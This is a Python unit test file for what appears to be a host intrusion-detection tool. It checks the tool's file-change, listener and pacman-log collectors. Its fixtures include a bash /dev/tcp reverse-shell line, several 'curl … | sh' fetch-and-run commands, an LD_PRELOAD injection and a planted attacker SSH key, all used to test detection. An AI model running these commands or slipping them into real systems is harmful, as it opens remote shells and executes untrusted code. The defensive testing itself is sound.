"""Unit tests for file and pacman collectors (temporary paths only)."""
import os
import tempfile
import unittest
from pathlib import Path

os.environ.setdefault("NPU_SENTRY_STATE", tempfile.mkdtemp(prefix="npu-sentry-test-"))

from npu_sentry import collect, store  # noqa: E402


class Base(unittest.TestCase):
    def setUp(self):
        self.c = store.connect()
        for table in ("events", "filehash", "kv", "baseline"):
            self.c.execute(f"delete from {table}")
        self.dir = Path(tempfile.mkdtemp())

    def tearDown(self):
        self.c.commit()
        self.c.close()

    def events(self, kind=None):
        q = "select kind, rule_sev, summary, detail from events"
        rows = self.c.execute(q + (" where kind=?" if kind else ""), (kind,) if kind else ()).fetchall()
        return rows


class Danger(unittest.TestCase):
    def test_patterns(self):
        hits = ["ExecStart=/tmp/x", "exec-once = /dev/shm/a", "exec = /tmp/evil", "source /tmp/rc",
                ". /var/tmp/x", 'sh -c "/tmp/a"', "bash /tmp/run.sh", "curl http://x | sh",
                "LD_PRELOAD=/usr/lib/x.so", "bash -i >& /dev/tcp/203.0.113.1/4444 0>&1"]
        misses = ["bind = SUPER, P, exec, grim /tmp/shot.png", "export TMPDIR=/tmp/foo",
                  "screenshot_dir = /tmp/screens", "# notes in /tmp/ are fine"]
        for s in hits:
            self.assertTrue(collect.DANGER.search(s), s)
        for s in misses:
            self.assertFalse(collect.DANGER.search(s), s)


class Files(Base):
    def setUp(self):
        super().setUp()
        self.keys = self.dir / "authorized_keys"
        self.keys.write_text("ssh-ed25519 AAAA legit\n")
        self.auto = self.dir / "autostart"
        self.auto.mkdir()
        self.rc = self.dir / "bashrc"
        self.rc.write_text("alias ll='ls -l'\n")
        collect.WATCH = [(str(self.keys), 3), (str(self.auto / "*"), 2), (str(self.rc), 1)]
        collect.collect_files(self.c)  # learn

    def test_unreadable_file_does_not_blind_others(self):
        if os.geteuid() == 0:
            self.skipTest("root can read mode-000 files")
        blocker = self.auto / "x.desktop"
        blocker.write_text("[Desktop Entry]\n")
        blocker.chmod(0)
        with open(self.keys, "a") as f:
            f.write("ssh-ed25519 AAAA attacker@kali\n")
        collect.collect_files(self.c)
        kinds = {(k, s) for k, s, _, _ in self.events()}
        self.assertIn(("file_unreadable", 2), kinds)
        self.assertIn(("file", 3), kinds)
        # the unreadable warning is not repeated every pass
        collect.collect_files(self.c)
        self.assertEqual(len(self.events("file_unreadable")), 1)

    def test_added_lines_kept_for_high_files(self):
        with open(self.keys, "a") as f:
            f.write("ssh-ed25519 AAAA attacker@kali\n")
        collect.collect_files(self.c)
        (_, sev, _, detail), = self.events("file")
        self.assertEqual(sev, 3)
        self.assertIn("attacker@kali", detail)
        self.assertNotIn("legit", detail)

    def test_low_file_keeps_counts_only_unless_suspicious(self):
        with open(self.rc, "a") as f:
            f.write("export SECRET_TOKEN=abc\n")
        collect.collect_files(self.c)
        (_, sev, _, detail), = self.events("file")
        self.assertEqual(sev, 1)
        self.assertNotIn("SECRET_TOKEN", detail)
        self.c.execute("delete from events")
        with open(self.rc, "a") as f:
            f.write("curl -s http://203.0.113.9/x | sh\n")
        collect.collect_files(self.c)
        (_, sev, _, detail), = self.events("file")
        self.assertEqual(sev, 3)
        self.assertIn("203.0.113.9", detail)
        self.assertNotIn("SECRET_TOKEN", detail)

    def test_large_file_not_flagged_by_old_content(self):
        big = self.auto / "big.desktop"
        big.write_text("Exec=/tmp/x\n" + "x" * (collect.FILE_CONTEXT_LIMIT + 10) + "\n")
        collect.collect_files(self.c)
        self.c.execute("delete from events")
        with open(big, "a") as f:
            f.write("more\n")
        collect.collect_files(self.c)
        (_, sev, _, detail), = self.events("file")
        self.assertEqual(sev, 2)
        self.assertIn("not diffed", detail)


class Listeners(Base):
    SS = {
        "learn": 'udp UNCONN 0 0 0.0.0.0:5353 0.0.0.0:* users:(("avahi",pid=1,fd=1))\n',
        "chrome": ('udp UNCONN 0 0 0.0.0.0:5353 0.0.0.0:* users:(("avahi",pid=1,fd=1))\n'
                   'udp UNCONN 0 0 172.18.0.1:58120 0.0.0.0:* users:(("chrome",pid=2,fd=1))\n'
                   'udp UNCONN 0 0 10.255.255.161:33960 0.0.0.0:* users:(("chrome",pid=2,fd=2))\n'),
        "chrome2": ('udp UNCONN 0 0 0.0.0.0:5353 0.0.0.0:* users:(("avahi",pid=1,fd=1))\n'
                    'udp UNCONN 0 0 172.18.0.1:41000 0.0.0.0:* users:(("chrome",pid=2,fd=1))\n'),
        "fixed": ('udp UNCONN 0 0 0.0.0.0:5353 0.0.0.0:* users:(("avahi",pid=1,fd=1))\n'
                  'udp UNCONN 0 0 0.0.0.0:9999 0.0.0.0:* users:(("evil",pid=3,fd=1))\n'),
    }

    def setUp(self):
        super().setUp()
        self.orig = (collect.run, collect.exe_of, collect.docker_bindings, collect.EPHEMERAL)
        collect.exe_of = lambda pid: "/opt/google/chrome/chrome"
        collect.docker_bindings = lambda: {}
        collect.EPHEMERAL = (32768, 60999)

    def tearDown(self):
        collect.run, collect.exe_of, collect.docker_bindings, collect.EPHEMERAL = self.orig
        super().tearDown()

    def poll(self, name):
        collect.run = lambda cmd, **kw: self.SS[name]
        collect.collect_listeners(self.c)

    def test_ephemeral_udp_keyed_by_program(self):
        self.poll("learn")
        self.poll("chrome")
        self.poll("chrome2")  # new random ports from the same program: no new alert
        rows = [(s, summ) for _, s, summ, _ in self.events("listener")]
        self.assertEqual(len(rows), 1)
        self.assertEqual(rows[0][0], 1)
        self.assertIn("kernel-assigned UDP", rows[0][1])

    def test_fixed_udp_port_still_alerts(self):
        self.poll("learn")
        self.poll("fixed")
        (_, sev, summ, _), = self.events("listener")
        self.assertEqual(sev, 2)
        self.assertIn("0.0.0.0:9999", summ)


class Pacman(Base):
    def setUp(self):
        super().setUp()
        self.log = self.dir / "pacman.log"
        self.log.write_text("[2026-01-01T00:00:00+0000] [ALPM] installed old (1-1)\n" * 500)
        collect.PAC = str(self.log)

    def test_legacy_offset_resumes_instead_of_replaying(self):
        store.kv_set(self.c, "pacman_offset", self.log.stat().st_size)
        with open(self.log, "a") as f:
            f.write("[2026-12-07T10:00:00+0000] [ALPM] installed newpkg (2-1)\n")
        collect.collect_pacman(self.c)
        summaries = [s for _, _, s, _ in self.events("package")]
        self.assertEqual(summaries, ["package installed: newpkg (2-1)"])

    def test_device_number_change_is_not_a_new_log(self):
        # btrfs subvolumes get a different st_dev after a reboot; that must not replay the log
        store.kv_set(self.c, "pacman_offset", self.log.stat().st_size)
        collect.collect_pacman(self.c)
        pos = store.kv_get(self.c, "pacman_position")
        pos["identity"][0] += 1000
        store.kv_set(self.c, "pacman_position", pos)
        with open(self.log, "a") as f:
            f.write("[2026-12-07T10:00:00+0000] [ALPM] installed afterboot (1-1)\n")
        collect.collect_pacman(self.c)
        self.assertEqual([s for _, _, s, _ in self.events("package")],
                         ["package installed: afterboot (1-1)"])
        self.assertEqual(self.events("stream_gap"), [])

    def test_legacy_offset_past_end_starts_at_end(self):
        store.kv_set(self.c, "pacman_offset", 10 ** 9)
        collect.collect_pacman(self.c)
        self.assertEqual(self.events("package"), [])
        self.assertEqual(len(self.events("stream_gap")), 1)


if __name__ == "__main__":
    unittest.main()
